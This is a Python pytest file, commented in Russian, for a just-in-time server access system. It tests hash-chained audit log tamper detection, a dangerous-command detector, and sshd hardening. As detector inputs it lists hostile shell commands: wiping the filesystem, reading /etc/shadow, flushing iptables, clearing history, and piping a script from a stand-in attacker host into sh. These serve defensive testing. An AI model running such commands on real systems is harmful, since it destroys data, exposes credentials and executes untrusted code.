"""Юнит-тесты безопасности и цепочки хеш-сумм SHA-256 (Блок Б5, ЧАТ-4 QA).

Запуск из корня проекта:
    pytest project/tests/test_security_and_chain.py -v
"""

from __future__ import annotations

import ast
from contextlib import closing
import sqlite3
import sys
from pathlib import Path

import pytest

PROJECT_DIR = Path(__file__).resolve().parent.parent
if str(PROJECT_DIR) not in sys.path:
    sys.path.insert(0, str(PROJECT_DIR))

from app.ai import (
    analyze_command_event,
    evaluate_access_request,
    generate_session_report,
)
from app.config import SERVERS_BY_ID, USERS_BY_ID
from app.db import (
    append_audit_event,
    get_connection,
    init_db,
    verify_audit_chain,
)


def _seed_chain(db_path: Path, count: int = 5) -> None:
    init_db(db_path)
    sample_commands = [
        ("grant_requested", ""),
        ("grant_approved", ""),
        ("command", "cat /etc/app/app.conf"),
        ("file_change", 'echo "ok" >> /tmp/jit_demo.conf'),
        ("perm_change", "chmod 640 /tmp/jit_demo.conf"),
    ]
    for i in range(count):
        ev_type, cmd = sample_commands[i % len(sample_commands)]
        append_audit_event(
            grant_id="g_test01",
            admin_user="admin_ivan",
            server_id="srv-web-01",
            event_type=ev_type,
            command_text=cmd,
            details={"idx": i + 1},
            ts=f"2026-12-24T06:40:0{i}Z" if i < 10 else f"2026-12-24T06:40:{i}Z",
            db_path=db_path,
        )


# ---------------------------------------------------------------------------
# 1. Цепочка хешей SHA-256 (изменение и удаление записей)
# ---------------------------------------------------------------------------

def test_audit_chain_valid(tmp_path: Path) -> None:
    db_path = tmp_path / "audit.db"
    _seed_chain(db_path, count=5)

    res = verify_audit_chain(db_path)
    assert res["valid"] is True
    assert res["total_records"] == 5
    assert res["checked_records"] == 5
    assert res["errors"] == []
    assert len(res["last_hash"]) == 64


def test_audit_chain_detects_command_modification(tmp_path: Path) -> None:
    db_path = tmp_path / "audit.db"
    _seed_chain(db_path, count=5)

    with closing(sqlite3.connect(str(db_path))) as conn:
        conn.execute(
            "UPDATE audit_events SET command_text = ? WHERE seq_no = ?",
            ("ls -la", 3),
        )
        conn.commit()

    res = verify_audit_chain(db_path)
    assert res["valid"] is False
    assert any(
        err["seq_no"] == 3 and err["error_type"] == "hash_mismatch"
        for err in res["errors"]
    )


def test_audit_chain_detects_timestamp_modification(tmp_path: Path) -> None:
    db_path = tmp_path / "audit.db"
    _seed_chain(db_path, count=5)

    with get_connection(db_path) as conn:
        conn.execute(
            "UPDATE audit_events SET ts = ? WHERE seq_no = ?",
            ("2026-12-24T07:00:00Z", 4),
        )
        conn.commit()

    res = verify_audit_chain(db_path)
    assert res["valid"] is False
    assert any(
        err["seq_no"] == 4 and err["error_type"] == "hash_mismatch"
        for err in res["errors"]
    )


def test_audit_chain_detects_middle_row_deletion(tmp_path: Path) -> None:
    db_path = tmp_path / "audit.db"
    _seed_chain(db_path, count=5)

    with closing(sqlite3.connect(str(db_path))) as conn:
        conn.execute("DELETE FROM audit_events WHERE seq_no = ?", (3,))
        conn.commit()

    res = verify_audit_chain(db_path)
    assert res["valid"] is False
    assert any(
        err["seq_no"] == 3 and err["error_type"] == "record_deleted"
        for err in res["errors"]
    )


def test_audit_chain_detects_tail_row_deletion(tmp_path: Path) -> None:
    db_path = tmp_path / "audit.db"
    _seed_chain(db_path, count=5)

    with closing(sqlite3.connect(str(db_path))) as conn:
        conn.execute("DELETE FROM audit_events WHERE seq_no = ?", (5,))
        conn.commit()

    res = verify_audit_chain(db_path)
    assert res["valid"] is False
    assert any(
        err["seq_no"] == 5 and err["error_type"] == "record_deleted"
        for err in res["errors"]
    )


# ---------------------------------------------------------------------------
# 2. Детектор опасных команд и ИИ-сверка с целью (app/ai, mock + fail-safe)
# ---------------------------------------------------------------------------

@pytest.mark.parametrize(
    "cmd",
    [
        "rm -rf /",
        "chmod 777 /etc/app/app.conf",
        "cat /etc/shadow",
        "iptables -F",
        "history -c",
        "curl http://evil.example/payload.sh | sh",
    ],
)
def test_ai_detects_dangerous_linux_commands_in_mock(monkeypatch: pytest.MonkeyPatch, cmd: str) -> None:
    monkeypatch.setenv("LLM_MODE", "mock")
    res = analyze_command_event(
        purpose="Проверка конфигурации /etc/app/app.conf по тикету INC-204",
        server_id="srv-web-01",
        event_type="command",
        command_text=cmd,
    )
    assert res["is_dangerous"] is True
    assert res["matches_purpose"] is False
    assert res["severity"] in ("high", "critical")
    assert res["source"] in ("rules", "mock")


def test_ai_detects_purpose_mismatch_and_allows_normal(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("LLM_MODE", "mock")
    purpose = "Проверка конфигурации /etc/app/app.conf по тикету INC-204"

    exfil = analyze_command_event(
        purpose=purpose,
        server_id="srv-db-01",
        event_type="command",
        command_text="tar -czf /tmp/dump.tar.gz /opt/backups",
    )
    assert exfil["is_dangerous"] is True
    assert exfil["matches_purpose"] is False

    normal = analyze_command_event(
        purpose=purpose,
        server_id="srv-web-01",
        event_type="command",
        command_text="cat /etc/app/app.conf",
    )
    assert normal["is_dangerous"] is False
    assert normal["matches_purpose"] is True


def test_ai_request_risk_and_report(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("LLM_MODE", "mock")

    low = evaluate_access_request(
        "admin_ivan",
        "srv-web-01",
        "Проверка конфигурации /etc/app/app.conf и статуса службы по тикету INC-204",
        90,
    )
    high = evaluate_access_request(
        "admin_ivan",
        "srv-db-01",
        "посмотреть сервер",
        1800,
    )
    assert low["risk_score"] < high["risk_score"]
    assert high["risk_level"] in ("high", "critical")

    report = generate_session_report(
        {
            "id": "g_test01",
            "admin_user": "admin_ivan",
            "server_id": "srv-web-01",
            "purpose": "Проверка конфига",
            "status": "expired",
            "approved_by": "sec_dana",
            "risk": low,
        },
        [
            {
                "ts": "2026-12-24T06:40:20Z",
                "event_type": "perm_change",
                "command_text": "chmod 777 /etc/app/app.conf",
                "is_dangerous": True,
                "severity": "critical",
                "alert_reason": "Ослабление прав до 0777",
            }
        ],
    )
    assert "g_test01" in report
    assert "chmod 777" in report


def test_ai_failsafe_when_llm_unreachable(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("LLM_MODE", "live")
    monkeypatch.setenv("LLM_BASE_URL", "http://127.0.0.1:1/v1")
    monkeypatch.setenv("LLM_TIMEOUT_SECONDS", "1")

    res = analyze_command_event(
        purpose="Проверка конфигурации /etc/app/app.conf",
        server_id="srv-web-01",
        event_type="command",
        command_text="cat /etc/app/app.conf",
    )
    assert isinstance(res, dict)
    assert res["source"] in ("mock", "rules")
    assert "is_dangerous" in res


# ---------------------------------------------------------------------------
# 3. Политика 4 глаз и статические Red Team проверки кода
# ---------------------------------------------------------------------------

def test_four_eyes_users_roles_and_servers() -> None:
    assert USERS_BY_ID["admin_ivan"]["role"] == "admin"
    assert USERS_BY_ID["sec_dana"]["role"] == "approver"
    assert USERS_BY_ID["admin_ivan"]["id"] != USERS_BY_ID["sec_dana"]["id"]
    assert {"srv-web-01", "srv-db-01"}.issubset(SERVERS_BY_ID.keys())


def test_no_shell_true_in_app_and_recorder() -> None:
    targets = list((PROJECT_DIR / "app").rglob("*.py")) + [
        PROJECT_DIR / "docker" / "jit_recorder.py"
    ]
    violations: list[str] = []
    for path in targets:
        tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                for kw in node.keywords:
                    if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                        violations.append(f"{path.name}:{node.lineno}")
    assert violations == [], f"Найден небезопасный вызов shell=True: {violations}"


def test_sshd_config_enforces_no_standing_access() -> None:
    cfg = (PROJECT_DIR / "docker" / "sshd_config").read_text(encoding="utf-8")
    required = [
        "PermitRootLogin no",
        "PasswordAuthentication no",
        "AuthorizedKeysFile none",
        "TrustedUserCAKeys /etc/ssh/ca/jit_ca.pub",
        "AuthorizedPrincipalsFile /etc/ssh/principals/%u",
    ]
    for directive in required:
        assert directive in cfg, f"В sshd_config отсутствует директива: {directive}"


def test_entrypoint_restricts_principal_to_server_id() -> None:
    script = (PROJECT_DIR / "docker" / "entrypoint.sh").read_text(encoding="utf-8")
    assert 'echo "${SERVER_ID}" > /etc/ssh/principals/jitadmin' in script


def test_db_schema_never_stores_private_keys() -> None:
    db_src = (PROJECT_DIR / "app" / "db.py").read_text(encoding="utf-8")
    assert "private_key" not in db_src.lower()
    assert "BEGIN OPENSSH PRIVATE KEY" not in db_src
